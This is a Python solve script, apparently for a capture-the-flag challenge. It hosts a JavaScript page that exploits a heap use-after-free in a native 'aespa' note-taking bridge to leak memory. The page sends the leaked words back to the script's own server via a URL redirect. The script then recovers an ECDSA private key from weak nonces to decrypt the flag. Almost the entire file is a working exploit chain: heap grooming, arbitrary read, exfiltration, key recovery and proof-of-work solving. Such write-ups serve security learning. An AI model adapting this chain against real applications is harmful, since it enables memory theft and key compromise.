#!/usr/bin/env python3

import argparse
from hashlib import sha256
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from math import isqrt
import re
from threading import Event, Thread
from urllib.parse import parse_qs, urlparse

from Crypto.Cipher import AES
from pwn import *


N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
SHIFT = 1 << 128

MESSAGES = (
    b"Lord, grant me the strength to accept the things I cannot change; "
    b"Courage to change the things I can; And wisdom to know the difference.",
    b"Wherever There Is Light, There Are Always Shadows",
)

DONE = Event()

EXPLOIT = b"""<!doctype html>
<meta charset="utf-8">
<script>
const JUNK = [0x4a, 0];
const add = data => aespa.secure_addNote(data);
const del = index => aespa.secure_deleteNote(index);
const edit = (index, data) => aespa.secure_edit(data.concat(0), index);
const read = index => BigInt(aespa.secure_getId(index));

function p64(value) {
    const data = [];
    for (let i = 0; i < 8; i++, value >>= 8n)
        data.push(Number(value & 0xffn));
    return data;
}

function writeExact(index, data) {
    const temporary = data.map(byte => byte || 0xff);
    edit(index, temporary);

    for (let i = data.length - 1; i >= 0; i--) {
        if (data[i] !== 0)
            continue;

        const prefix = temporary.slice(0, i + 1);
        prefix[i] = 0;
        edit(index, prefix);
    }
}

const a = add(JUNK);
const b = add(JUNK);
add(JUNK);

del(a);
del(b);

const heap = read(a) - 0x40n;

add(JUNK);
add(JUNK);

let note1 = add(JUNK);
let note2 = add(JUNK);

const note1Address = heap + 0xa0n;
const secrets = heap + 0xe0n;
const shortBinHead = heap + 0x10n;

aespa.secure_encryption();

const leak = [read(note2)];

for (let offset = 8n; offset < 0xc0n; offset += 8n) {
    del(note1);

    writeExact(
        note1,
        p64(secrets - 0x20n + offset).concat(p64(shortBinHead))
    );
    writeExact(
        note2,
        p64(0x20n).concat(p64(0n), p64(note1Address))
    );

    note1 = add(JUNK);
    note2 = add(JUNK);
    leak.push(read(note2));
    del(note2);
}

location.href = "/?d=" + leak.map(word => word.toString(16)).join(".");
</script>
"""


def compact(internal_signature):
    return internal_signature[:32][::-1] + internal_signature[32:][::-1]


def recover_flag(leak):
    raw = b"".join(
        int(word, 16).to_bytes(8, "little")
        for word in leak.split(".")
    )

    signatures = (
        compact(raw[0x00:0x40]),
        compact(raw[0x50:0x90]),
    )
    ciphertext = raw[0xA0:0xC0]

    hashes = tuple(sha256(message).digest() for message in MESSAGES)
    z1, z2 = (int.from_bytes(value, "big") for value in hashes)
    m1, m2 = (int.from_bytes(value[:16], "big") for value in hashes)

    r1 = int.from_bytes(signatures[0][:32], "big")
    s1 = int.from_bytes(signatures[0][32:], "big")
    r2 = int.from_bytes(signatures[1][:32], "big")
    s2 = int.from_bytes(signatures[1][32:], "big")
    r1_inverse = pow(r1, -1, N)
    r2_inverse = pow(r2, -1, N)

    for candidate1 in (s1, N - s1):
        for candidate2 in (s2, N - s2):
            p1 = candidate1 * SHIFT * r1_inverse % N
            q1 = (candidate1 * m1 - z1) * r1_inverse % N
            p2 = candidate2 * SHIFT * r2_inverse % N
            q2 = (candidate2 * m2 - z2) * r2_inverse % N
            denominator = (p1 - p2) % N

            if denominator == 0:
                continue

            upper = (q2 - q1) * pow(denominator, -1, N) % N
            if upper >= SHIFT:
                continue

            nonce1 = upper * SHIFT + m1
            nonce2 = upper * SHIFT + m2
            private_key = (
                (candidate1 * nonce1 - z1) * r1_inverse
            ) % N

            if private_key >> 128 != upper:
                continue
            if (candidate2 * nonce2 - z2 - r2 * private_key) % N:
                continue

            private_bytes = private_key.to_bytes(32, "big")
            key = sha256(private_bytes).digest()[:16]
            plaintext = AES.new(
                key,
                AES.MODE_CBC,
                private_bytes[:16],
            ).decrypt(ciphertext)
            padding = plaintext[-1]

            return plaintext[:-padding].decode()

    raise ValueError("private key recovery failed")


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        query = parse_qs(urlparse(self.path).query)

        if "d" in query:
            flag = recover_flag(query["d"][0])
            print(flag)
            DONE.set()
            body = b"ok"
            content_type = "text/plain"
        else:
            body = EXPLOIT
            content_type = "text/html; charset=utf-8"

        self.send_response(200)
        self.send_header("Content-Type", content_type)
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *_):
        pass


def solve_pow(generator, prime, target):
    lower = 1 << 24
    size = (1 << 25) - lower + 1
    width = isqrt(size) + 1

    baby_steps = {}
    value = 1
    for exponent in range(width):
        baby_steps.setdefault(value, exponent)
        value = value * generator % prime

    reduced = target * pow(pow(generator, lower, prime), -1, prime) % prime
    stride = pow(pow(generator, width, prime), -1, prime)

    for giant_step in range(width + 1):
        if reduced in baby_steps:
            exponent = giant_step * width + baby_steps[reduced]
            if exponent < size:
                return lower + exponent
        reduced = reduced * stride % prime

    raise ValueError("PoW solution not found")


def submit_url(host, port, url):
    with remote(host, port, level="error") as connection:
        banner = connection.recvuntil(b"x: ")
        generator, prime, target = map(
            int,
            re.search(
                rb"(\d+)\^x mod (\d+) == (\d+)",
                banner,
            ).groups(),
        )
        solution = solve_pow(generator, prime, target)
        connection.sendline(str(solution).encode())
        connection.recvuntil(b"URL to analyze:")
        connection.sendline(url.encode())


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--bind", default="0.0.0.0")
    parser.add_argument("--port", type=int, default=8000)
    parser.add_argument("--url-host", default="127.0.0.1")
    parser.add_argument("--remote", nargs=2, metavar=("HOST", "PORT"))
    args = parser.parse_args()

    url = f"http://{args.url_host}:{args.port}/"
    print(url)

    server = ThreadingHTTPServer((args.bind, args.port), Handler)
    if args.remote is None:
        try:
            server.serve_forever()
        except KeyboardInterrupt:
            pass
        return

    Thread(target=server.serve_forever, daemon=True).start()
    submit_url(args.remote[0], int(args.remote[1]), url)
    DONE.wait(30)


if __name__ == "__main__":
    main()
